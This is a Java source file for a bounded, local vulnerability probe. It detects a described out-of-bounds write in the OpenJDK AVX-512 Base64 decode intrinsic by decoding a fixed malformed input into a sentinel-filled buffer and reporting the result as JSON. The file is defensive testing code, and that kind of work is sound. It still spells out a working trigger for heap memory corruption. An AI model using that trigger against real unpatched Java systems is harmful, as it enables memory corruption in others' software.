import java.util.ArrayList;
import java.util.Arrays;
import java.util.Base64;
import java.util.List;

/**
 * Base64BoundedProbe — bounded local probe for the Java4Shell Base64 decode
 * intrinsic out-of-bounds write (heap memory corruption in the OpenJDK x86-64
 * AVX-512 Base64 intrinsic; fixed in 17.0.21.1, 21.0.13.1, 25.0.5.1, 27.0.1.1).
 *
 * Scope of the claim: this program measures only a 4096-byte array that it
 * allocates and owns. "reproduced" means bytes past the expected logical
 * output were overwritten inside this process — a bounded out-of-bounds write
 * observation and nothing more. It performs no network, process, file,
 * reflection or dynamic-loading activity, accepts no payload or target input,
 * and never claims command execution.
 *
 * Documented trigger shape (per Java major; primary sources: Calif.io,
 * "The Tail of Base64", calif.io/java4shell; CVE-2026-114938; intrinsic
 * introduced by JDK-8268276, fixed by JDK-8393212): the intrinsic
 * miscalculates the padded-tail store mask; a malformed input whose remaining
 * tail is a lone padding quantum underflows the output mask and writes 64
 * bytes starting at the expected logical output offset. The trigger is
 * 'A' * 64 + '=' for affected majors 21/25/27, and 'A' * 128 + '=' on OpenJDK
 * 17 (higher block threshold). The valid prefix decodes to expectedOutput
 * bytes (48, or 96 on 17); the buggy write covers
 * [expectedOutput, expectedOutput + 63]; the two boundary bytes are partial
 * in-band writes, so the exact oracle is the 62-byte region
 * [expectedOutput + 2, expectedOutput + 63] — [50, 111] for 21/25/27 and
 * [98, 159] for 17.
 *
 * Classification: only the exact 62-byte oracle with an intact decoded prefix
 * is "reproduced". Zero sentinel changes with an intact prefix is
 * "not_reproduced". Anything else — an overrun beyond the 64-byte window, a
 * partial oracle, or prefix contamination — is "unexpected" (probe exit 2,
 * promoted by the runner to control_failed), never an ordinary
 * "not_reproduced".
 *
 * Mode: a single fixed label, "normal" or "mitigated", selected by the A/B
 * runner (the mitigated run is launched with -XX:-UseBASE64Intrinsics). The
 * label is output metadata only; any other argument is an error.
 *
 * Exit codes: 0 = reproduced, 2 = not reproduced or unexpected (the JSONL
 * status field distinguishes them), 3 = error. Non-reproduction is
 * inconclusive, never proof of safety: a patched runtime, a CPU without
 * AVX-512 VBMI, or a JIT that never selects the intrinsic all produce
 * "not_reproduced".
 */
public final class Base64BoundedProbe {

    private static final String SCHEMA = "java4shell-probe/1";

    /** Sentinel byte filling the destination before the malformed decode. */
    private static final byte SENTINEL = (byte) 0x5a;

    /** Exact oracle: 62 bytes changed, from oracleStart to oracleStart + 61. */
    private static final int EXPECTED_CHANGED = 62;

    /** Valid-only warmup iterations so C2 compiles the intrinsic decode path. */
    private static final int WARMUP_ITERATIONS = 200_000;

    private static final int EXIT_REPRODUCED = 0;
    private static final int EXIT_NOT_REPRODUCED = 2;
    private static final int EXIT_ERROR = 3;

    /** Prevents the warmup loop from being optimized away. */
    private static volatile int sink;

    private Base64BoundedProbe() {
    }

    public static void main(String[] args) {
        if (args.length == 1 && (args[0].equals("normal") || args[0].equals("mitigated"))) {
            run(args[0]);
        } else {
            emit("invalid", "error", 0, -1, -1,
                    withExtra(baseLimitations(), "usage: single fixed mode label required: normal | mitigated"));
            System.exit(EXIT_ERROR);
        }
    }

    private static void run(String mode) {
        List<String> limitations = baseLimitations();
        String arch = System.getProperty("os.arch", "unknown");
        if (!arch.equals("amd64") && !arch.equals("x86_64")) {
            limitations.add("non-x86-64-arch");
        }

        int major;
        try {
            major = runtimeMajor();
        } catch (NumberFormatException failure) {
            limitations.add("unparseable-runtime-version");
            emit(mode, "error", 0, -1, -1, limitations);
            System.exit(EXIT_ERROR);
            return;
        }
        if (major < 17) {
            limitations.add("major-line-before-affected-range");
        } else if (major > 27) {
            limitations.add("untracked-major-line");
        }

        // Documented Java-major trigger shape.
        int triggerChars = major == 17 ? 128 : 64;
        int expectedOutput = (triggerChars / 4) * 3;
        int oracleStart = expectedOutput + 2;
        int oracleLastExpected = oracleStart + EXPECTED_CHANGED - 1;

        Base64.Decoder decoder = Base64.getDecoder();
        byte[] valid = new byte[triggerChars];
        Arrays.fill(valid, (byte) 'A');
        byte[] malformed = Arrays.copyOf(valid, triggerChars + 1);
        malformed[triggerChars] = (byte) '=';

        byte[] destination = new byte[4096];
        int changed = 0;
        int first = -1;
        int last = -1;
        int firstPrefixMismatch = -1;
        try {
            // Warmup: valid Base64 only, until C2 selects the intrinsic path.
            for (int i = 0; i < WARMUP_ITERATIONS; i++) {
                sink += decoder.decode(valid, destination);
            }

            // Single malformed decode into the oversized sentinel destination.
            Arrays.fill(destination, SENTINEL);
            boolean rejected = false;
            try {
                sink += decoder.decode(malformed, destination);
            } catch (IllegalArgumentException expected) {
                rejected = true;
            }
            if (!rejected) {
                limitations.add("malformed-input-not-rejected");
                emit(mode, "error", 0, -1, -1, limitations);
                System.exit(EXIT_ERROR);
                return;
            }

            // Prefix integrity: the valid prefix must decode intact to
            // expectedOutput zero bytes ('A' is Base64 alphabet index 0). Any
            // other value is contamination and can never count as a valid
            // reproduction.
            for (int i = 0; i < expectedOutput; i++) {
                if (destination[i] != 0) {
                    firstPrefixMismatch = i;
                    break;
                }
            }

            // Oracle: count sentinel changes from oracleStart to the end of
            // the allocated array, so an overrun beyond the 64-byte window is
            // measured instead of silently folded into the window.
            for (int i = oracleStart; i < destination.length; i++) {
                if (destination[i] != SENTINEL) {
                    changed++;
                    if (first < 0) {
                        first = i;
                    }
                    last = i;
                }
            }
        } catch (RuntimeException failure) {
            limitations.add("probe-exception:" + failure.getClass().getSimpleName());
            emit(mode, "error", 0, -1, -1, limitations);
            System.exit(EXIT_ERROR);
            return;
        }

        if (firstPrefixMismatch >= 0) {
            limitations.add("prefix-contamination-at-" + firstPrefixMismatch);
            emit(mode, "unexpected", changed, first, last, limitations);
            System.exit(EXIT_NOT_REPRODUCED);
            return;
        }
        if (changed == EXPECTED_CHANGED && first == oracleStart && last == oracleLastExpected) {
            emit(mode, "reproduced", changed, first, last, limitations);
            System.exit(EXIT_REPRODUCED);
            return;
        }
        if (changed == 0) {
            emit(mode, "not_reproduced", changed, first, last, limitations);
            System.exit(EXIT_NOT_REPRODUCED);
            return;
        }
        if (last > oracleLastExpected) {
            limitations.add("overrun-beyond-64-byte-window");
        }
        if (last <= oracleLastExpected) {
            limitations.add("partial-oracle-window");
        }
        limitations.add("unexpected-write-shape");
        emit(mode, "unexpected", changed, first, last, limitations);
        System.exit(EXIT_NOT_REPRODUCED);
    }

    private static int runtimeMajor() {
        String spec = System.getProperty("java.specification.version", "");
        if (spec.startsWith("1.")) {
            spec = spec.substring(2);
        }
        int dot = spec.indexOf('.');
        return Integer.parseInt((dot < 0 ? spec : spec.substring(0, dot)).trim());
    }

    private static List<String> baseLimitations() {
        List<String> out = new ArrayList<>();
        out.add("measures only this process-owned 4096-byte sentinel destination");
        out.add("requires x86-64 AVX-512 VBMI and C2 selecting the Base64 intrinsic");
        out.add("non-reproduction is inconclusive and never proves absence of the defect");
        out.add("no remote, application or target inference");
        return out;
    }

    private static List<String> withExtra(List<String> base, String extra) {
        List<String> out = new ArrayList<>(base);
        out.add(extra);
        return out;
    }

    private static void emit(String mode, String status, int changed, int first, int last,
            List<String> limitations) {
        StringBuilder sb = new StringBuilder(320);
        sb.append("{\"schema\":\"").append(SCHEMA).append('"');
        sb.append(",\"mode\":\"").append(escape(mode)).append('"');
        sb.append(",\"runtime\":\"").append(escape(runtimeVersion())).append('"');
        sb.append(",\"arch\":\"").append(escape(osArch())).append('"');
        sb.append(",\"status\":\"").append(escape(status)).append('"');
        sb.append(",\"changed\":").append(changed);
        sb.append(",\"first\":").append(first);
        sb.append(",\"last\":").append(last);
        sb.append(",\"limitations\":[");
        for (int i = 0; i < limitations.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            sb.append('"').append(escape(limitations.get(i))).append('"');
        }
        sb.append("]}");
        System.out.println(sb);
    }

    private static String runtimeVersion() {
        return System.getProperty("java.runtime.version", "unknown");
    }

    private static String osArch() {
        return System.getProperty("os.arch", "unknown");
    }

    private static String escape(String value) {
        StringBuilder sb = new StringBuilder(value.length() + 8);
        for (int i = 0; i < value.length(); i++) {
            char c = value.charAt(i);
            if (c == '"' || c == '\\') {
                sb.append('\\').append(c);
            } else if (c < 0x20 || c > 0x7e) {
                sb.append('?');
            } else {
                sb.append(c);
            }
        }
        return sb.toString();
    }
}
